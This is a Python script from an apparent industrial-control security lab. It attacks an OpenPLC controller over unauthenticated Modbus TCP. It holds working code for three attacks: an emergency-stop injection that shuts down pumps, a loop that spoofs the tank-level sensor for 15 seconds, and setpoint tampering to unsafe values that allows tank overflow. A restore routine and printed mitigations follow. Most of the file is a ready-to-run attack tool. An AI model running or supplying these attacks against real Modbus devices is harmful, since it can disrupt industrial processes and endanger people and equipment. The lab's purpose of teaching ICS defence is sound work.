#!/usr/bin/env python3
"""
Lab 2 — Modbus Attack Scenarios
Four attack techniques against OpenPLC, no authentication required.

  1  Emergency Stop  — write HR8=1, all pumps shut down immediately
  2  Sensor Spoof    — write HR0 to a false level, PLC makes wrong decisions
  3  Setpoint Tamper — silently raise limits to dangerous values
  4  Restore         — reset to safe defaults

Run: python3 scripts/02_modbus_attack.py [1|2|3|4]
"""
import os, sys, time, argparse
from pymodbus.client import ModbusTcpClient
from colorama import Fore, Style, init
init(autoreset=True)

PLC_IP   = os.getenv("PLC_IP",   "192.168.10.10")
PLC_PORT = int(os.getenv("PLC_PORT", "502"))

# OpenPLC %MW registers map to Modbus holding registers starting at offset 1024
# (MIN_16B_RANGE in modbus.cpp). So %MW0 = HR1024, %MW8 = HR1032, etc.
MB = 1024   # Modbus register base for %MW variables


def get_client():
    c = ModbusTcpClient(PLC_IP, port=PLC_PORT)
    if not c.connect():
        print(f"{Fore.RED}[!] Cannot connect to {PLC_IP}:{PLC_PORT}{Style.RESET_ALL}")
        sys.exit(1)
    return c


def read_state(c):
    r = c.read_holding_registers(MB, count=10, slave=1)
    return r.registers if not r.isError() else [0]*10


# ── Attack 1: Emergency Stop ───────────────────────────────────
def attack_estop(c):
    print(f"\n{Fore.RED}[ATTACK 1] Emergency Stop Injection{Style.RESET_ALL}")
    print("  Writing HR8 = 1  (emergency_stop)")
    print("  Effect: PLC logic forces pump_1_cmd=0 and pump_2_cmd=0")

    before = read_state(c)
    print(f"\n  Before: Pump1={'ON' if before[2] else 'OFF'}  "
          f"Level={before[0]/10:.1f}%  EStop={before[8]}")

    c.write_register(MB+8, 1, slave=1)
    time.sleep(0.3)
    after = read_state(c)

    print(f"  After:  Pump1={'ON' if after[2] else 'OFF'}  "
          f"Level={after[0]/10:.1f}%  EStop={after[8]}")

    if not after[2]:
        print(f"\n  {Fore.GREEN}✓ Attack successful — pump stopped{Style.RESET_ALL}")
        print(f"  Tank drains at 1.5 units/s — empties in ~{after[0]/15:.0f}s")
    else:
        print(f"\n  {Fore.YELLOW}⚠  Pump still running — PLC may not have processed scan yet{Style.RESET_ALL}")

    print(f"\n  Mitigation: network-level access control, Modbus write restrictions")
    print(f"  Run option 4 to restore normal operation.")


# ── Attack 2: Sensor Spoofing ──────────────────────────────────
def attack_fake_sensor(c):
    print(f"\n{Fore.RED}[ATTACK 2] Sensor Data Manipulation{Style.RESET_ALL}")
    print("  Writing HR0 = 950  (fake tank level = 95%)")
    print("  Effect: PLC sees tank as almost full → stops pump")
    print("          Real tank continues draining → risk of running dry\n")

    before = read_state(c)
    real_level = before[0]
    print(f"  Real level before attack: {real_level/10:.1f}%")
    print(f"  Injecting fake level: 95% (950)")
    print(f"  Running for 15 seconds...\n")

    start = time.time()
    try:
        while time.time() - start < 15:
            c.write_register(MB+0, 950, slave=1)  # Fake high level
            state = read_state(c)
            print(f"  Level(fake)={state[0]/10:.0f}%  "
                  f"Pump1={'ON' if state[2] else 'OFF'}  "
                  f"HighAlarm={'ALARM' if state[4] else 'OK'}    ",
                  end="\r")
            time.sleep(0.5)
    except KeyboardInterrupt:
        pass

    print(f"\n\n  {Fore.GREEN}✓ Sensor spoof demonstrated{Style.RESET_ALL}")
    print(f"  The FUXA HMI was showing ~95% full while real level drained.")
    print(f"  This can cause a plant to run dry without operators noticing.")
    print(f"\n  Mitigation: encrypted Modbus (TLS), anomaly detection,")
    print(f"  compare sensor data against expected physical model.")


# ── Attack 3: Setpoint Manipulation ───────────────────────────
def attack_setpoints(c):
    print(f"\n{Fore.RED}[ATTACK 3] Setpoint Manipulation{Style.RESET_ALL}")
    print("  Changing control setpoints to dangerous values:")
    print("  HR6 (sp_high): 800 → 990  (tank can fill to 99%)")
    print("  HR7 (sp_low):  200 → 10   (pump only starts when nearly empty)\n")

    before = read_state(c)
    print(f"  Before: sp_high={before[6]}  sp_low={before[7]}")

    c.write_registers(MB+6, [990, 10], slave=1)
    time.sleep(0.2)
    after = read_state(c)

    print(f"  After:  sp_high={after[6]}  sp_low={after[7]}")
    print(f"\n  {Fore.GREEN}✓ Setpoints modified{Style.RESET_ALL}")
    print(f"  Tank will now fill to 99% before pump stops.")
    print(f"  No alarm until level > 90% (HR4). Physical overflow possible.")
    print(f"  This is a 'slow burn' attack — may not be noticed for hours.")
    print(f"\n  Mitigation: integrity check on setpoints, change notifications in SCADA.")


# ── Restore ────────────────────────────────────────────────────
def restore(c):
    print(f"\n{Fore.YELLOW}[RESTORE] Resetting to safe defaults{Style.RESET_ALL}")
    c.write_register(MB+8, 0, slave=1)           # Clear e-stop
    c.write_registers(MB+6, [800, 200], slave=1) # Restore setpoints
    time.sleep(0.3)
    s = read_state(c)
    print(f"  EStop={s[8]}  sp_high={s[6]}  sp_low={s[7]}  Pump1={'ON' if s[2] else 'OFF'}")
    print(f"  {Fore.GREEN}✓ System restored{Style.RESET_ALL}")


ATTACKS = {
    "1": ("Emergency Stop Injection", attack_estop),
    "2": ("Sensor Data Manipulation", attack_fake_sensor),
    "3": ("Setpoint Manipulation",    attack_setpoints),
    "4": ("Restore Normal Operation", restore),
}


def main():
    parser = argparse.ArgumentParser(description="Modbus attack scenarios")
    parser.add_argument("attack", nargs="?", choices=["1","2","3","4"])
    args = parser.parse_args()

    print(f"\n{Fore.RED}{'='*62}")
    print("  Modbus Attack Tool  —  EDUCATIONAL USE ONLY")
    print(f"{'='*62}{Style.RESET_ALL}")

    choice = args.attack
    if not choice:
        print("\n  Select attack scenario:")
        for k, (name, _) in ATTACKS.items():
            print(f"    [{k}] {name}")
        choice = input("\n  Choice [1-4]: ").strip()

    if choice not in ATTACKS:
        print("Invalid choice.")
        sys.exit(1)

    name, fn = ATTACKS[choice]
    print(f"\n  Connecting to {PLC_IP}:{PLC_PORT}...")
    c = get_client()
    print(f"  {Fore.GREEN}Connected{Style.RESET_ALL}\n")
    fn(c)
    c.close()


if __name__ == "__main__":
    main()
